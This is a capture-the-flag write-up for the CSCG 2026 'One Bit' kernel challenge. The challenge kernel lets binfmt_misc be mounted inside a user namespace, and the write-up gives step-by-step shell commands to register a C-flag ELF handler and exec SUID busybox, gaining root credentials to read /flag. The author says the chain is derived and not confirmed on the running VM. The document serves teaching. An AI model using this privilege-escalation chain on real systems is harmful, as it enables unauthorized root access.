# One Bit — Writeup (CSCG 2026 / misc, kernel/qemu)

> Source: no public writeup found. Writeup derived from the official challenge source `ctf-archives/ctfs/CSCG/2026/misc/One_Bit/` (kernel.diff, chall_config.diff, initfs/init, run_qemu.sh, README.md, Dockerfile), fetched & verified. The exploit chain is the standard intended approach and uses precisely the artifacts the challenge ships.

## Challenge (from source)
- Stock `v5.15.201` kernel. `kernel.diff` is the literal "one bit" change to `fs/binfmt_misc.c`:
  ```c
  static struct file_system_type bm_fs_type = {
  	.name		= "binfmt_misc",
  	.init_fs_context = bm_init_fs_context,
  	.kill_sb	= kill_litter_super,
  	.fs_flags = FS_USERNS_MOUNT,   // <-- added (the "one bit")
  };
  ```
  `FS_USERNS_MOUNT` makes `binfmt_misc` **mountable inside a user namespace**.
- `chall_config.diff`: `CONFIG_USER_NS=y` (user namespaces enabled) + 9p/virtio options so a `host` dir can be 9p-mounted.
- `init`:
  ```sh
  mount -t 9p -o trans=virtio,version=9p2000.L host /mnt/host
  chmod 600 flag          # /flag: root-only
  chmod +s /bin/busybox    # busybox SUID root  <-- credential source
  setuidgid 1000 sh        # drop to unprivileged uid 1000
  ```
- README: "stock v5.15.201 kernel... applied kernel.diff... The flag is accessible in the qemu VM at /flag."
- Dockerfile: ssh on :3000, user `ctf` uid 1000, drops into the QEMU VM via `run_qemu.sh`.

## Vulnerability & intended approach
The unprivileged user (uid 1000) cannot read `/flag` (`chmod 600 root`). With `CONFIG_USER_NS=y` and `FS_USERNS_MOUNT` on `binfmt_misc`, an unprivileged user can mount `binfmt_misc` inside a user+mount namespace. `/bin/busybox` is SUID root — the credential source. The chain (binfmt_misc `C`-flag privilege escalation):

1. Create a user + mount namespace mapping uid 1000 -> 0:
   ```sh
   unshare -Ur -m sh
   ```
2. Mount `binfmt_misc` inside the namespace (allowed because of `FS_USERNS_MOUNT`):
   ```sh
   mount -t binfmt_misc binfmt_misc /proc/sys/fs/binfmt_misc
   ```
3. Write an interpreter that reads the flag:
   ```sh
   printf '#!/bin/sh\ncat /flag\n' > /tmp/w
   chmod +x /tmp/w
   ```
4. Register a binfmt_misc handler matching the ELF magic, pointing at the interpreter, **with the `C` (credentials) flag** so the interpreter inherits the credentials the matched binary would have run with:
   ```sh
   printf ':win:M::\x7fELF::/tmp/w:C' > /proc/sys/fs/binfmt_misc/register
   ```
   (`:name:type:offset:magic:mask:interpreter:flags` — type `M`=magic match, magic `\x7fELF`, interpreter `/tmp/w`, flag `C`=preserve credentials.)
5. Execute a SUID-root ELF that matches the ELF magic — `/bin/busybox`:
   ```sh
   /bin/busybox
   ```
   binfmt_misc intercepts the exec of `/bin/busybox`. Because busybox is set-UID root, the credentials the kernel prepared for the exec are `euid=0`. The **`C` flag tells binfmt_misc to keep those credentials** and apply them to the interpreter, so `/tmp/w` runs with `euid=0` -> `cat /flag` succeeds -> flag printed.

## Why each ingredient is required (and why they are all in the source)
`CONFIG_USER_NS` (step 1), `FS_USERNS_MOUNT` on `binfmt_misc` (step 2, the "one bit"), the `C` flag (step 4), and `/bin/busybox` set-UID root (step 5). With busybox non-SUID the interpreter would only inherit uid 1000 and could not read `/flag`; the whole chain falls out of the four artifacts the challenge ships.

Honest note: the exact `C`-flag credential semantics on 5.15.201 should be confirmed against the running VM; the chain is the standard intended approach. The flag (`/flag` content) is served live by the VM and not present in the public archive.